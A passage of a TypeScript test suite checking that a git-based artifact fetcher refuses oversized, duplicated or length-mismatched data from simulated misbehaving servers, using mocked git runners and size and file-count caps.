      calls.push({ args: [...args], ...(opts.input ? { input: Buffer.from(opts.input).toString('utf8') } : {}) });
      return remoteGit(args, opts);
    };
    const fetched = await fetchHomeArtifact(c.root, { url: HOME_URL, ref: TAG('0.1.0') }, { maxTotalBytes: 64 * KIB, git: recording });
    expect(Buffer.from(fetched.files.get('specs/button.md')!)).toEqual(SPEC);
    const wanted = calls.filter((x) => x.args.includes('fetch') && x.args.includes('--stdin')).map((x) => x.input ?? '');
    const specOid = git(home, 'rev-parse', `${TAG('0.1.0')}:specs/button.md`).trim();
    const artifactOid = git(home, 'rev-parse', `${TAG('0.1.0')}:${ARTIFACT_PATH}`).trim();
    const assetOid = git(home, 'rev-parse', `${TAG('0.1.0')}:assets/big.bin`).trim();
    expect(wanted.join('')).toContain(specOid);
    expect(wanted.join('')).toContain(artifactOid);
    expect(wanted.join('')).not.toContain(assetOid);
  });

  it('refuses a server that sends more than the listed blobs, by the scratch folder’s size after the fetch', async () => {
    const c = hostileConsumer([{ path: 'specs/button.md', mode: '100644', bytes: SPEC }], { 'specs/button.md': sha256(SPEC) });
    git(path.join(c.root, HOME_URL), 'config', 'uploadpack.allowFilter', 'true'); // test input
    // test input: a runner that stands for a server sending 200 KiB more than the ids it was asked for
    const flooding: GitRunner = async (args, opts) => {
      const r = await remoteGit(args, opts);
      const at = scratchOf(args);
      if (args.includes('--stdin') && at !== undefined) fs.writeFileSync(path.join(at, 'objects', 'pack', 'extra.pack'), randomBytes(200 * KIB));
      return r;
    };
    await expect(fetchHomeArtifact(c.root, { url: HOME_URL, ref: TAG('0.1.0') }, { maxTotalBytes: 64 * KIB, git: flooding })).rejects.toThrow(/more than/);
  });

  it('refuses an artifact that lists more files than the cap, naming the count, before it fetches any of them', async () => {
    const c = consumer();
    const count = Object.keys(rel('0.1.0').artifact.files).length;
    const calls: string[][] = [];
    const recording: GitRunner = (args, opts) => {
      calls.push([...args]);
      return remoteGit(args, opts);
    };
    await expect(fetchHomeArtifact(c.root, { url: HOME_URL, ref: TAG('0.1.0') }, { maxFiles: 2, git: recording })).rejects.toThrow(`lists ${count} files`);
    expect(calls.filter((a) => a.includes('--batch'))).toHaveLength(1); // tokens-dist/artifact.json alone
  });

  it('refuses listed files past the total cap together, naming the file that passes it', async () => {
    const page = Buffer.from(`${'# a line of a long spec (test input)\n'.repeat(800)}`); // ~30 KiB that compresses well
    const entries = ['a', 'b', 'c'].map((n) => ({ path: `specs/${n}.md`, mode: '100644', bytes: page }));
    const c = hostileConsumer(entries, Object.fromEntries(entries.map((e) => [e.path, sha256(page)])));
    await expect(fetchHomeArtifact(c.root, { url: HOME_URL, ref: TAG('0.1.0') }, { maxTotalBytes: 64 * KIB })).rejects.toThrow(/specs\/c\.md .*65536 bytes together/);
    // under the cap the same home is fetched
    expect((await fetchHomeArtifact(c.root, { url: HOME_URL, ref: TAG('0.1.0') }, { maxTotalBytes: 128 * KIB })).files.size).toBe(4);
  });

  it('refuses a tree that holds a path twice', async () => {
    const c = consumer();
    // test input: a runner that stands for a tree listing tokens-dist/artifact.json twice
    const twice: GitRunner = async (args, opts) => {
      const r = await remoteGit(args, opts);
      if (!args.includes('ls-tree')) return r;
      const records = Buffer.from(r.stdout).toString('latin1').split('\0');
      const artifact = records.find((x) => x.endsWith(`\t${ARTIFACT_PATH}`))!;
      return { ...r, stdout: Buffer.from(`${artifact}\0${Buffer.from(r.stdout).toString('latin1')}`, 'latin1') };
    };
    await expect(fetchHomeArtifact(c.root, { url: HOME_URL, ref: TAG('0.1.0') }, { git: twice })).rejects.toThrow(`${ARTIFACT_PATH} is in the home's tree twice`);
  });

  it('refuses a blob cat-file --batch reads at another length than batch-check gave', async () => {
    const c = consumer();
    // test input: a runner that stands for a reader returning one byte more for the first blob of the listed files
    const longer: GitRunner = async (args, opts) => {
      const r = await remoteGit(args, opts);
      const input = opts.input === undefined ? '' : Buffer.from(opts.input).toString('utf8');
      if (!args.includes('--batch') || input.split('\n').filter(Boolean).length < 2) return r;
      const out = Buffer.from(r.stdout);
      const nl = out.indexOf(0x0a);
      const [oid, type, size] = out.subarray(0, nl).toString('latin1').split(' ');
      const grown = Number(size) + 1;
      const body = out.subarray(nl + 1, nl + 1 + Number(size));
      const rest = out.subarray(nl + 1 + Number(size));
      return { ...r, stdout: Buffer.concat([Buffer.from(`${oid} ${type} ${grown}\n`), body, Buffer.from('x'), rest]) };
    };
    await expect(fetchHomeArtifact(c.root, { url: HOME_URL, ref: TAG('0.1.0') }, { git: longer })).rejects.toThrow(/read as \d+ bytes/);
  });
});
